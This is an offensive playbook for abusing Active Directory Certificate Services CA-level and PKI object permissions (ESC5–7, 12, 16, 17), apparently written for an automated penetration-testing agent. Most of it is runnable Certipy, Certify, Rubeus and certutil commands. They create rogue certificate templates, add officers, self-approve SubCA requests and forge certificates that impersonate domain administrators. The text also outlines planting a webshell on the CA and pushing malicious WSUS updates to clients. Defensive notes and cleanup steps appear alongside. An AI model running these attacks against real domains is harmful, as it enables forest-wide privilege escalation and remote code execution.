# ADCS — CA-Level & PKI Object ACL Abuse

## CA-Level & PKI Object Access Control Abuse

Root cause: excessive rights over the CA object itself, or over other
securable AD-CS-related objects (the `CN=Public Key Services,...` container
tree, `NTAuthCertificates`, the CA server's own computer object) — as
opposed to over a single template (ESC4).

### ESC5 — Vulnerable PKI Object Access Control

`WRITE` over the `pKIEnrollmentService` object, the
Certificate Templates container, or the CA server's AD computer object
(→ RBCD/Shadow Credentials/UnPAC-the-Hash against the CA machine account)
all lead to compromising the PKI. Path: SYSTEM on a child-domain DC
→ duplicate a template via `certsrv.msc`, grant enroll rights + client auth
+ SAN specification with no manager approval, publish it to the CA, then
exploit it like ESC1 to jump from child-domain DA to forest Enterprise
Admin.

### Creating a missing ("phantom") template object

When no existing published template is abusable but you hold rights over the PKI
containers, you can **create the template object yourself** — the container-level
version of ESC4/ESC5. ACL prerequisites, checked first:

```bash
# CreateChild (or GenericAll/WriteDACL) on the Certificate Templates container:
dacledit.py -action read -principal <you> -target-dn 'CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=lab,DC=local' $DOMAIN/$USER:$PASS
Get-ADObjectAcl ... | …   # Windows equivalent
# and, to make the CA actually issue from it, write on the CA's
# pKIEnrollmentService object (certificateTemplates attribute) — ESC5-class right:
dacledit.py -action read -principal <you> -target <CA-enrollment-service-DN> $DOMAIN/$USER:$PASS
```

With both: create an owned `pKICertificateTemplate` object under
`CN=Certificate Templates,…` (clone the attributes of an existing template, then set
the ESC1 shape: `msPKI-Certificate-Name-Flag` = 1 (ENROLLEE_SUPPLIES_SUBJECT),
`msPKI-RA-Signature` = 0, client-auth EKU, enrollment rights granted to your own
principal, no manager approval), publish it by adding its CN to the CA's
`certificateTemplates`, then request from it:

```powershell
New-ADObject -Name 'Assessment-<id>' -Type 'pKICertificateTemplate' -Path 'CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=lab,DC=local' -OtherAttributes @{...}
# publish: add 'Assessment-<id>' to the pKIEnrollmentService's certificateTemplates
```
```bash
/opt/tools/Certipy/venv/bin/certipy req -u "$USER@$DOMAIN" -p "$PASS" -dc-ip $DC_IP -target "$CA_HOST" -ca "$CA" -template 'Assessment-<id>' -upn "administrator@$DOMAIN" -sid "$ADMIN_SID"
```

**Reversible owned-template proof**: everything above is created under your own
name — `record_fixture` the template object and the CA-attribute change before
creating them; cleanup removes the template from the CA's `certificateTemplates`
and deletes the object (`Remove-ADObject`), verified by re-querying both. Creating
AD objects is a `state-change` gate. If either ACL prerequisite is missing, the
route is dead — report the missing right, don't improvise around it.

### ESC6 — `EDITF_ATTRIBUTESUBJECTALTNAME2`

CA-wide flag: when set, *every* published client-auth template accepts a user-specified SAN, even
without `ENROLLEE_SUPPLIES_SUBJECT` (the default `User` qualifies). Since the May 2022 CA update
embeds the requester's SID extension, a victim UPN in the SAN fails the KDC's SID check in every
mode: ESC6 pays off combined with ESC9/ESC16 (extension absent), where `-sid` adds the victim's
SID as a SAN URL the KDC honours even under Full Enforcement — or against an unpatched CA plus a
weak-mapping DC.

```bash
/opt/tools/Certipy/venv/bin/certipy find -u "$USER@$DOMAIN" -p "$PASS" -dc-ip $DC_IP -stdout | grep "User Specified SAN"
Certify.exe cas    # UserSpecifiedSAN flag state
# an ESC9 template, or any client-auth template on an ESC16 CA
/opt/tools/Certipy/venv/bin/certipy req -u "$USER@$DOMAIN" -p "$PASS" -dc-ip $DC_IP -target "$CA_HOST" -ca "$CA" \
  -template "$NO_SID_EXT_TEMPLATE" -upn "administrator@$DOMAIN" -sid "$ADMIN_SID"
Certify.exe request /ca:dc.domain.local\domain-DC-CA /template:User /altname:DomAdmin
```

Mitigation/detection reference: `certutil.exe -config "CA\CA01" -setreg "policy\EditFlags" -EDITF_ATTRIBUTESUBJECTALTNAME2`.

### ESC7 — Vulnerable Certificate Authority Access Control

`ManageCA` ("CA administrator") or `ManageCertificates` ("Officer") rights
over the CA object, held by a low-priv principal.

```bash
# Path A: ManageCA + able to restart CertSvc → flip EDITF_ATTRIBUTESUBJECTALTNAME2 remotely, exploit as ESC6
/opt/tools/Certipy/venv/bin/certipy ca -u 'user@domain.local' -p 'Pass' -dc-ip $DC_IP -target-ip $ADCS_IP -ca 'DOMAIN-CA' -add-officer 'user'
Certify.exe setconfig /enablesan /restart
Certify.exe request /template:User /altname:super.adm
Certify.exe setconfig /removeapproval /restart    # or: Certify.exe issue /id:<REQUEST_ID> to approve individually

# Path B: ManageCA + ManageCertificates, can't restart CertSvc → abuse the built-in SubCA template
# (only DA/EA can normally enroll; a standard user's attempt fails but still gets a request ID + local privkey)
/opt/tools/Certipy/venv/bin/certipy ca -u 'user@domain.local' -p 'Pass' -dc-ip $DC_IP -target-ip $ADCS_IP -ca 'DOMAIN-CA' -enable-template 'SubCA'
/opt/tools/Certipy/venv/bin/certipy req -u 'user@domain.local' -p 'Pass' -dc-ip $DC_IP -target-ip $ADCS_IP -ca 'DOMAIN-CA' -template 'SubCA' \
  -upn 'administrator@domain.local' -sid "$ADMIN_SID"
/opt/tools/Certipy/venv/bin/certipy ca -u 'user@domain.local' -p 'Pass' -dc-ip $DC_IP -target-ip $ADCS_IP -ca 'DOMAIN-CA' -issue-request <REQ_ID>   # approve own failed request
/opt/tools/Certipy/venv/bin/certipy req -u 'user@domain.local' -p 'Pass' -dc-ip $DC_IP -target-ip $ADCS_IP -ca 'DOMAIN-CA' -retrieve <REQ_ID>

# Revert (record_cleanup both until done): same options with -remove-officer 'user' / -disable-template 'SubCA'
```

`ManageCA` alone can also be leveraged for RCE on the CA host by writing a
webshell into a CA-writable path via `Certify.exe writefile`.

The Officer role ("Issue and Manage Certificates") can call MS-CSRA `ICertAdmin::SetExtension` on
a **pending** request, then issue it. Template-defined extensions are rewritten at issuance, but
one the template does not define survives: add an **issuance policy**
whose OID is group-linked (`msDS-OIDToGroupLink`, the ESC13 mechanism), so the issued cert logs
on with that group's membership. Needs an enrollable client-auth template with manager approval
(`PEND_ALL_REQUESTS`) and any group-linked enterprise OID. No LDAP object is written.

```powershell
Certify.exe enum-templates --filter-enabled --filter-client-auth --filter-manager-approval --hide-admins
Certify.exe enum-pkiobjects --show-linked-oids                                   # group-linked issuance-policy OIDs
Certify.exe request --ca <CA_HOST>\<CA_NAME> --template <APPROVAL_TEMPLATE>       # pending: keep the request ID + printed private key
Certify.exe manage-ca --ca <CA_HOST>\<CA_NAME> --issuance-policy <REQ_ID>:<LINKED_OID>   # SetExtension on the pending request
Certify.exe manage-ca --ca <CA_HOST>\<CA_NAME> --issue-id <REQ_ID>
Certify.exe request-download --ca <CA_HOST>\<CA_NAME> --id <REQ_ID> --private-key <B64_KEY>
Rubeus.exe asktgt /user:<you> /certificate:<B64_PFX> /ptt                         # the token carries the linked group
```

Certipy 5.1.0 has no `SetExtension` (`certipy ca` only issues or denies — check `certipy -h`):
from Linux, `certipy find -oids` finds the linked OID, `certipy ca ... -issue-request <REQ_ID>`
approves and `certipy req ... -retrieve <REQ_ID>` downloads, but the injection itself needs
Certify 2.0 from a Windows foothold (not in the image: operator-provisioned). The issued cert
stays valid until expiry/revocation: `record_cleanup` (held-capability) with the request ID.

### ESC17 — Server-Auth EKU + Enrollee Supplies Subject (TLS MITM)

Certipy 5.1.0 has ESC17 checks in `find`; confirm the template shape and its enrollment rights by
hand. A certificate requested for another host's name is the exploit, not a probe.

A template combining **Server Authentication EKU** with **CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT** lets
a low-priv enrollee mint a cert for **any DNS name**. Worked chain: **ADCS → WSUS → client
RCE**:

1. Enroll in the vulnerable template with a SAN of the **WSUS server's**
   FQDN (shape is ESC1's, only the EKU differs — Server Auth instead of
   Client Auth).
2. From a network-adjacent position (ARP spoof / the wsuks toolkit's
   integrated spoofing), MITM the HTTP(S) traffic from clients to the WSUS
   server and terminate TLS with your forged cert.
3. Serve a **malicious update** (psf/WSUS payload); HTTPS-enabled WSUS
   clients install it as SYSTEM → code execution on every patching client.

Detection is template-level: any template a low-priv user can enroll in
that supplies SAN *and* allows Server Authentication (or Any Purpose / no
EKU) is ESC17 — restricting EKU to Client Auth (the ESC1
mitigation) does **not** fix it, and WSUS's own certificate pinning
(ConfigMgr 2103+ / the `WindowsServerUpdateServices` cert store) is rarely
configured. Mitigation is the template itself: restrict
ENROLLEE_SUPPLIES_SUBJECT and enrollment rights, require manager approval.
For the WSUS half of the chain (identifying the WSUS server via GPO/
registry, update poisoning), see `skill_ref('sccm-methodology', 'scom-wsus')` § WSUS.

Tooling note: **Certify 2.0** parses the full CA config needed for ESC11/ESC15/ESC16 detection and
adds `manage-template`/`manage-ca`; **CertiHound** exports ESC1–17 + GoldenCert findings as
BloodHound-CE-compatible graphs (off PATH in the image:
`/root/.local/share/pipx/venvs/netexec/bin/certihound` — check `-h`) — run alongside Certipy on
any ADCS pass.

### ESC12 — CA Private Key on a YubiHSM

CA stores its private key on a **YubiHSM2** hardware device; the
authentication key/password needed to unlock it sits in cleartext at
`HKLM\SOFTWARE\Yubico\YubiHSM\AuthKeysetPassword`. Any shell access on the
root CA server (even low-priv) is enough to sign arbitrary certificates.

```powershell
certutil -addstore -user my .\Root-CA.cer
certutil -csp "YubiHSM Key Storage Provider" -repairstore -user my <CA-Common-Name>
certutil -sign ./user.crt new.crt @extension.inf     # extension.inf sets 2.5.29.17 (SAN) UPN=Administrator@domain
openssl.exe pkcs12 -export -in new.crt -inkey user.key -out admin.pfx
Rubeus.exe asktgt /user:Administrator /certificate:admin.pfx /domain:domain.local /dc:$DC_IP /show /nowrap
```

### ESC16 — Security Extension Disabled on the CA

A CA-wide variant of ESC9/ESC10: the CA omits `szOID_NTDS_CA_SECURITY_EXT` (the
`DisableExtensionList` CA-config value, or KB5014754 not applied), so every template on that CA
behaves like ESC9. Same GenericWrite→UPN-rewrite exploitation; only against a Compatibility-mode
DC (table in `references/adcs-templates.md`), or when the CA is also ESC6 — then `-sid` lands the target's SID in a SAN URL
(`tag:microsoft.com,2022-09-14:sid:<SID>`) the KDC honours even under Full Enforcement.
